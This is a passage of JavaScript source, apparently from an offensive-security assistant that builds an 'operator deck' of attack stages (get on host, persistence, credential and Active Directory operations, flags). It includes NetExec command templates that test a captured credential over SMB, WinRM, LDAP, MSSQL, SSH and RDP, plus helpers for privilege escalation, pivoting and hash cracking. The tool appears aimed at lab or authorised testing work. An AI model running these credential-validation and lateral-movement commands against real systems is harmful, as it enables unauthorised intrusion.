            id: 'validate-cred-step',
            label: 'Validate Credential Across Services',
            tool: 'nxc',
            locus: 'remote',
            done: hasFact('credential.validated'),
            variantLabel: 'nxc:',
            note: 'Paste the NetExec output to record validated services, shares, and Pwn3d! admin access (use --local for machine-local accounts).',
            variants: [
              { id: 'nxc-smb', label: 'smb --shares', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " --shares" },
              { id: 'nxc-local', label: '--local', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " --local-auth" },
              { id: 'nxc-winrm', label: 'winrm', tool: 'nxc', locus: 'remote', command: "nxc winrm " + target + " " + nxcAuth },
              { id: 'nxc-ldap', label: 'ldap', tool: 'nxc', locus: 'remote', command: "nxc ldap " + target + " " + nxcAuth },
              { id: 'nxc-mssql', label: 'mssql', tool: 'nxc', locus: 'remote', command: "nxc mssql " + target + " " + nxcAuth + " -q 'SELECT SYSTEM_USER, IS_SRVROLEMEMBER(\"sysadmin\");'" },
              { id: 'nxc-ssh', label: 'ssh', tool: 'nxc', locus: 'remote', command: "nxc ssh " + target + " " + nxcAuth },
              { id: 'nxc-rdp', label: 'rdp', tool: 'nxc', locus: 'remote', command: "nxc rdp " + target + " " + nxcAuth }
            ]
          }
        ]
      }, deckVariantSel)
    ];

    var rawTabs = [
      { id: 'flags', title: 'Flags & Proof', icon: 'flag', lanes: flagLanes },
      { id: 'shells', title: 'Get On Host', icon: 'terminal', lanes: shellLanes },
      { id: 'persistence', title: 'Persistence & Accounts', icon: 'key', lanes: persistenceLanes },
      { id: 'shares', title: 'Shares & File Transfer', icon: 'folder', lanes: sharesLanes },
      { id: 'credops', title: 'Cred & AD Ops', icon: 'zap', lanes: credopsLanes }
    ];

    var readyLaneCount = 0;
    var tabs = rawTabs.map(function (t) {
      var rCount = (t.lanes || []).filter(function (l) { return l.status === 'ready'; }).length;
      readyLaneCount += rCount;
      return {
        id: t.id,
        title: t.title,
        label: t.title,
        icon: t.icon,
        readyCount: rCount,
        lanes: t.lanes
      };
    });

    var uiDeckSel = (eng.ui && eng.ui.deckSel) || {};
    var uiLaneMap = (eng.ui && eng.ui.operatorDeckLane && typeof eng.ui.operatorDeckLane === 'object') ? eng.ui.operatorDeckLane : {};
    var reqTabId = opts.tabId || (eng.ui && (eng.ui.operatorDeckTab || eng.ui.deckTab)) || uiDeckSel.tabId || '';
    var reqLaneId = opts.laneId || (reqTabId && uiLaneMap[reqTabId]) || (eng.ui && eng.ui.deckLane) || uiDeckSel.laneId || (reqTabId && uiDeckSel[reqTabId]) || '';

    var selectedTab = tabs.filter(function (t) { return t.id === reqTabId; })[0];
    if (!selectedTab) {
      selectedTab = tabs.filter(function (t) { return t.readyCount > 0; })[0] || tabs[0];
    }

    var selectedLane = (selectedTab.lanes || []).filter(function (l) { return l.id === reqLaneId; })[0];
    if (!selectedLane && selectedTab.id === 'flags' && needsBothFlagsOnHost) {
      var bothLane = (selectedTab.lanes || []).filter(function (l) { return l.id === 'both-flags-onhost' && l.status === 'ready'; })[0];
      if (bothLane) selectedLane = bothLane;
    }
    if (!selectedLane) {
      selectedLane = (selectedTab.lanes || []).filter(function (l) { return l.status === 'ready' && !l.done; })[0]
        || (selectedTab.lanes || []).filter(function (l) { return l.status === 'ready'; })[0]
        || (selectedTab.lanes || [])[0] || null;
    }

    return {
      target: target,
      unlocked: unlocked,
      readyLaneCount: readyLaneCount,
      activeIdentity: activeIdentity,
      needsBothFlagsOnHost: !!needsBothFlagsOnHost,
      localFlagCapturedRemotely: !!localFlagCapturedRemotely,
      tabs: tabs,
      selectedTab: selectedTab,
      selectedLane: selectedLane,
      selectedTabId: selectedTab ? selectedTab.id : '',
      selectedLaneId: selectedLane ? selectedLane.id : ''
    };
  }

  OBOL.pathChooser = {
    IDS: PATH_CHOOSER_IDS,
    ACTION_TO_DECK: ACTION_TO_DECK,
    has: hasPathChooser,
    build: buildPathChooser,
    buildDeck: buildDeck,
    getOperatorDeck: buildDeck
  };

  OBOL.pack = {
    DEFAULT_PACK: DEFAULT_PACK,
    PACK_NAMES: PACK_NAMES,
    Action: Action,
    buildDeck: buildDeck,
    getOperatorDeck: buildDeck,
    isFlagHuntAction: isFlagHuntAction,
    isGuidedSequenceMove: isGuidedSequenceMove,
    deriveLocus: deriveLocus,
    deriveScope: deriveScope,
    locusRank: locusRank,
    commandLocus: commandLocus,
    commandExecutionLocus: commandExecutionLocus,
    commandIsOnHost: commandIsOnHost,
    moveCommandLoci: moveCommandLoci,
    defaultCommandLocus: defaultCommandLocus,
    STAGED_ONHOST_TOOLS: STAGED_ONHOST_TOOLS,
    requiredStagedTools: requiredStagedTools,
    requiredStagedTool: requiredStagedTool,
    isToolStagedOnHost: isToolStagedOnHost,
    credentialProbeAllowed: credentialProbeAllowed,
    computeLinuxSwitchCandidates: computeLinuxSwitchCandidates,
    commandTool: commandTool,
    commandToolkitRank: commandToolkitRank,
    isSwitchlessProbe: isSwitchlessProbe,
    commandSettled: commandSettled,
    commandIsEligible: commandIsEligible,
    preferredCommandIndex: preferredCommandIndex,
    potatoFamilyOf: potatoFamilyOf,
    analyzePotatoFailures: analyzePotatoFailures,
    needsSwitchedSudoStep: needsSwitchedSudoStep,
    needsPostPromotionAdminLogon: needsPostPromotionAdminLogon,
    isUacFilteredAdmin: isUacFilteredAdmin,
    isRdpOnlyUacFilteredAdmin: isRdpOnlyUacFilteredAdmin,
    isWinrmSslOnly: isWinrmSslOnly,
    isPivotRoutedTarget: isPivotRoutedTarget,
    isUnreachedPivotHost: isUnreachedPivotHost,
    ligoloAwaitingKernelRoute: ligoloAwaitingKernelRoute,
    resolvePivotSubnet: resolvePivotSubnet,
    ipInCidrPrefix: ipInCidrPrefix,
    moveToolkitRank: moveToolkitRank,
    friendly: friendly,
    chipLabel: chipLabel,
    FRIENDLY: FRIENDLY,
    opensUpNext: opensUpNext,
    hostOsFamily: hostOsFamily,
    osCompatible: osCompatible,
    normalizeOsName: normalizeOsName,
    actionsFromPackData: actionsFromPackData,
    loadPacks: loadPacks,
    nextActions: nextActions,
    nextActionsV2: nextActionsV2,
    rankActions: rankActions,
    isReportOnly: isReportOnly,
    // Shared fact-classification - the move linter (tools/move-lint.js) uses the SAME predicates the
    // ranker does, so a move that passes the lint is, by construction, one the ranker places sanely.
    GOALS: V2_GOALS,
    GOALS_NO_FLAGS: V2_GOALS_NO_FLAGS,
    isEvidenceFact: v2EvidenceFact,
    producesFoothold: v2ProducesFoothold,
    producesPrivilege: function (a) { for (var i = 0; i < a.produces.length; i++) if (V2_PRIV[a.produces[i]]) return true; return false; },
    isIndicated: v2Indicated,
    v2Earned: v2Earned,
    planPath: planPath,
    ranker: 'v2',
    lockedActions: lockedActions,
    blockedActions: blockedActions,
    hasUncrackedAsrep: hasUncrackedAsrep,
    collectUncrackedNtlmHashes: collectUncrackedNtlmHashes,
    accessEpoch: accessEpoch,
  };
})(typeof globalThis !== 'undefined' ? globalThis : this);
